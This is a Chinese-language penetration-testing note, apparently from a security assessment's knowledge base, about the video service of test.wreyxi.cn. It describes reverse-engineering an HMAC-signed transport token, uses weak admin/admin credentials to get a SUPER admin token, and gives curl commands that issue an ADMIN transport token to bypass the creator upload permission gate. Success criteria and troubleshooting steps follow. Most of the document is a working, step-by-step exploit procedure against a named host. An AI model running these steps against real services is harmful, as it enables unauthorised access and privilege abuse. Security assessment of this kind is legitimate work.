# 视频服务 transport token 签名算法逆向 + creator 上传权限门绕过

## 前置条件
1. test.wreyxi.cn SUPER admin token（弱凭据 admin/admin 已取得，见知识库 id=590 / finding #5227）。
2. 视频服务 transport token（kind=ADMIN，经 POST /api/media-uploads 签发）。

## 1) 签名算法（自研，已逆向）
token = base64url(payload) + "." + base64url(sig)
sig 解码后 32 字节 = HMAC-SHA256。
payload 结构示例（kind=ADMIN 时）：
{"purpose":"UPLOAD","id":"<mediaId>","scope":"global","kind":"ADMIN","session":"<sha256(admin_auth)>","exp":<unix ms>}

解码验证（payload 用 base64url，不足 4 补 '=='）：
python3 -c "import base64,json;print(json.loads(base64.urlsafe_b64decode('<payload_base64url>' + '==')))"

## 2) 对照实验定位 401 根因（PUT /uploads/:mediaId/chunks）
[A] kind=CREATOR token(PENDING) + 正确 mediaId → 401 {"message":"凭证或观看权限已失效"}
[B] 篡改签名 → 401 {"message":"视频凭证无效"}（签名校验失败）
[C] 正确 token + 错误 mediaId → 404 {"message":"视频不存在"}（mediaId 绑定）
[E] 无 Authorization / [F] usr_ token → 401 "视频凭证无效"

结论：401「凭证或观看权限已失效」是 creator PENDING 权限门，不是签名、过期或 mediaId 绑定问题。

## 3) 签发 kind=ADMIN transport token
curl -sk -H "Authorization: Bearer <SUPER admin token>" -H "Content-Type: application/json" \
  -X POST "https://test.wreyxi.cn/api/media-uploads" \
  -d '{"filename":"poc.mp4","fileSize":10,"checksum":"<sha256hex of content>"}'
# → 201 {"id":"<mediaId>",...,"transport":{"mediaId":"<mediaId>","origin":"https://v.wreyxi.cn","token":"<kind=ADMIN transport token>"}}

## 4) 用 ADMIN token 绕过权限门分片上传
curl -sk -H "Authorization: Bearer <kind=ADMIN transport token>" -H "Content-Type: application/json" \
  -X PUT "https://v.wreyxi.cn/uploads/<mediaId>/chunks" \
  -d '{"offset":0,"checksum":"<sha256hex of chunk>","data":"<base64 of chunk>"}'
# → HTTP 200 {"storageKey":"uploads/<64hex>/xxx.bin","uploadedBytes":10,"status":"UPLOADING"}

## 判据
- 200 + status=UPLOADING + uploadedBytes>0 → 成功。
- 401「凭证或观看权限已失效」→ 权限门，token 不是 ADMIN，换 ADMIN token。
- 401「视频凭证无效」→ 签名校验失败（篡改/过期/格式错）。
- 404「视频不存在」→ mediaId 与 token 不绑定。

## 失败常见原因
- 用了 CREATOR(PENDING) token 而非 ADMIN token。
- 签名被篡改或已过期（exp 为 unix 毫秒）。
- mediaId 与 token 不匹配。
- SUPER admin token 失效 → 重新登录 test.wreyxi.cn 再签发。